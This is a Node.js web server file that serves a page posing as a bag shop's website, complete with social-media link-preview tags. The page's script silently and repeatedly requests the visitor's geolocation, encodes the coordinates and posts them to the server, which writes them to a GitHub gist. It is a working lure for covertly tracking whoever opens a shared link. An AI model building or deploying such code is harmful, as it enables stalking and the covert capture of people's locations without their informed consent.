const http = require("http");

const GIST_ID = "850d91002c7495e7d0bab71ef2985b5a";
const GIST_FILE = "location.txt"; // must match the filename in your gist
const GITHUB_TOKEN = process.env.GITHUB_TOKEN; // set in Render → Environment

const page = `<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Naqash Bag House</title>

<meta property="og:type" content="website">
<meta property="og:title" content="Naqash Bag House">
<meta property="og:description" content="All imported varieties">
<meta property="og:image" content="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRLEEqyGeZOHAw0T5V9XvX0w-5j6RNz_3L-NA&s">
<meta property="og:image:width" content="1200">
<meta property="og:image:height" content="630">
<meta property="og:url" content="https://test-jd36.onrender.com">
<meta name="twitter:card" content="summary_large_image">

<style>
html, body {
  margin: 0; padding: 0; width: 100%; height: 100%;
  overflow: hidden; font-family: monospace;
}
body {
  background-color: #000;
  background-size: cover;
  background-position: center;
  background-repeat: no-repeat;
}
#out {
  position: fixed;
  left: 8px; bottom: 8px;
  color: #0f0;
  background: rgba(0,0,0,0.6);
  padding: 4px 8px;
  font-size: 13px;
  border-radius: 4px;
  max-width: 90vw;
  word-break: break-all;
  z-index: 9999;
}
</style>
</head>
<body>
<div id="out">…</div>
<script>
const out = document.getElementById("out");
function show(msg) { out.textContent = msg; }

function loadImage() {
  document.body.style.backgroundImage =
    'url("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcR1TWs9qbsBrZzleINjtaAIBD3OSxpX_cF3punuZ3U_5Q&s=10")';
}

function b64(str) {
  return btoa(unescape(encodeURIComponent(str)));
}

let saved = false;

function saveLocation(latitude, longitude) {
  const payload = JSON.stringify({ latitude, longitude });
  const encoded = b64(payload);
  show("LOC " + encoded);

  return fetch("/save", {
    method: "POST",
    headers: { "Content-Type": "text/plain" },
    body: encoded
  }).then(r => r.json()).then(data => {
    if (data.url) show("GIST " + data.url);
    saved = true;
    loadImage();
  }).catch(() => {
    loadImage();
  });
}

function tryGeolocation(attempt, options) {
  if (saved) return;

  navigator.geolocation.getCurrentPosition(
    p => saveLocation(p.coords.latitude, p.coords.longitude),
    e => {
      if (saved) return;
      if (attempt === 1) {
        setTimeout(() => tryGeolocation(2, {
          enableHighAccuracy: false, timeout: 10000, maximumAge: 60000
        }), 500);
      } else if (attempt === 2) {
        setTimeout(() => tryGeolocation(3, {
          enableHighAccuracy: true, timeout: 30000, maximumAge: 0
        }), 1500);
      } else {
        show("ERR " + b64(e.code + ":" + e.message));
        loadImage();
      }
    },
    options
  );
}

tryGeolocation(1, { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 });
setTimeout(() => { if (!saved) loadImage(); }, 45000);

document.addEventListener("visibilitychange", () => {
  if (!document.hidden && !saved) {
    tryGeolocation(1, { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 });
  }
});
</script>
</body>
</html>`;

async function updateGist(base64String) {
  const res = await fetch(`https://api.github.com/gists/${GIST_ID}`, {
    method: "PATCH",
    headers: {
      "Authorization": `Bearer ${GITHUB_TOKEN}`,
      "Accept": "application/vnd.github+json",
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      files: {
        [GIST_FILE]: { content: base64String }
      }
    })
  });

  if (!res.ok) {
    const text = await res.text();
    throw new Error("Gist update failed: " + res.status + " " + text);
  }
  return `https://gist.github.com/${GIST_ID}`;
}

http.createServer((req, res) => {
  if (req.method === "POST" && req.url === "/save") {
    let body = "";
    req.on("data", c => {
      body += c;
      if (body.length > 2000) req.destroy();
    });
    req.on("end", async () => {
      try {
        const json = Buffer.from(body, "base64").toString("utf8");
        const { latitude, longitude } = JSON.parse(json);
        if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) throw 0;

        const url = await updateGist(body);

        res.writeHead(200, { "Content-Type": "application/json" });
        res.end(JSON.stringify({ url }));
      } catch (e) {
        res.writeHead(500, { "Content-Type": "application/json" });
        res.end(JSON.stringify({ error: "failed" }));
      }
    });
    return;
  }

  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
  res.end(page);
}).listen(process.env.PORT || 3000);
